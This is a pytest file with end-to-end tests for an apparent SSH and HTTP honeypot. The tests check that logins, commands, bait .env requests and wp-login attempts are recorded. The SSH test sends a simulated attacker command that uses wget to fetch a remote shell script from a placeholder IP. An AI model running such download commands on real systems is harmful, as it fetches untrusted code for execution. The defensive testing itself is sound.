"""End-to-end tests: real SSH and HTTP clients against the running sensors."""

from __future__ import annotations

import asyncio
import json

import aiohttp
import asyncssh
import pytest

from beeflag.sensors.http_server import start_http_server
from beeflag.sensors.ssh_server import start_ssh_server
from beeflag.store import Recorder


@pytest.fixture
async def recorder(store):
    rec = Recorder(store)
    yield rec
    rec.close()


async def _connect(port: int, username: str, password: str):
    return await asyncssh.connect(
        "127.0.0.1", port, username=username, password=password, known_hosts=None,
        client_keys=None, preferred_auth="password",
    )


async def test_ssh_records_logins_and_commands(settings, store, recorder):
    server = await start_ssh_server(settings, recorder, port=0)
    port = server.sockets[0].getsockname()[1]
    try:
        with pytest.raises(asyncssh.PermissionDenied):
            await _connect(port, "root", "a-strong-password")

        async with await _connect(port, "root", "123456") as conn:
            result = await conn.run("uname -a; wget http://203.0.113.7/x.sh")
            assert result.stdout.startswith("Linux srv-prod-01")
            assert result.exit_status == 0

            async with conn.create_process(term_type="xterm") as process:
                process.stdin.write("whoami\n")
                await asyncio.sleep(0.3)
                process.stdin.write("exit\n")
                output = await asyncio.wait_for(process.stdout.read(), timeout=5)
                assert "root@srv-prod-01:~#" in output
                assert "root\r\n" in output
    finally:
        server.close()
        await server.wait_closed()

    await asyncio.sleep(0.3)  # let connection_lost run
    await recorder.drain()
    db = store.conn
    auth = db.execute("SELECT username, password, success FROM ssh_auth ORDER BY id").fetchall()
    assert [tuple(r) for r in auth] == [("root", "a-strong-password", 0), ("root", "123456", 1)]

    commands = [r["command"] for r in db.execute("SELECT command FROM ssh_commands ORDER BY id")]
    assert commands == ["uname -a; wget http://203.0.113.7/x.sh", "whoami", "exit"]
    downloads = db.execute("SELECT url FROM downloads").fetchall()
    assert [r["url"] for r in downloads] == ["http://203.0.113.7/x.sh"]

    sessions = db.execute("SELECT * FROM ssh_sessions ORDER BY started_at").fetchall()
    assert [s["login_success"] for s in sessions] == [0, 1]
    assert sessions[1]["username"] == "root" and sessions[1]["commands"] == 3
    assert all(s["client_version"].startswith("SSH-2.0-AsyncSSH") for s in sessions)
    assert all(s["ended_at"] is not None for s in sessions)

    ip = db.execute("SELECT * FROM ips").fetchone()
    assert ip["ip"] == "127.0.0.1" and ip["events"] > 5


async def test_http_serves_bait_and_records(settings, store, recorder):
    runner = await start_http_server(settings, recorder, port=0)
    port = runner.addresses[0][1]
    try:
        async with aiohttp.ClientSession() as http:
            async with http.get(f"http://127.0.0.1:{port}/.env",
                                headers={"User-Agent": "Mozilla/5.0 zgrab/0.x"}) as resp:
                assert resp.status == 200
                assert "DB_PASSWORD" in await resp.text()
                assert resp.headers["Server"] == "Apache/2.4.52 (Ubuntu)"
            async with http.post(f"http://127.0.0.1:{port}/wp-login.php",
                                 data={"log": "admin", "pwd": "admin"}) as resp:
                assert resp.status == 200
            async with http.get(f"http://127.0.0.1:{port}/nothing") as resp:
                assert resp.status == 404
    finally:
        await runner.cleanup()

    await recorder.drain()
    rows = store.conn.execute("SELECT * FROM http_requests ORDER BY id").fetchall()
    assert [(r["method"], r["path"], r["status"]) for r in rows] == [
        ("GET", "/.env", 200), ("POST", "/wp-login.php", 200), ("GET", "/nothing", 404),
    ]
    assert json.loads(rows[0]["tags"]) == ["env-file", "scanner", "honeytoken"]
    assert "pwd=admin" in rows[1]["body"]
    events = store.conn.execute("SELECT COUNT(*) FROM events WHERE type = 'http.request'")
    assert events.fetchone()[0] == 3
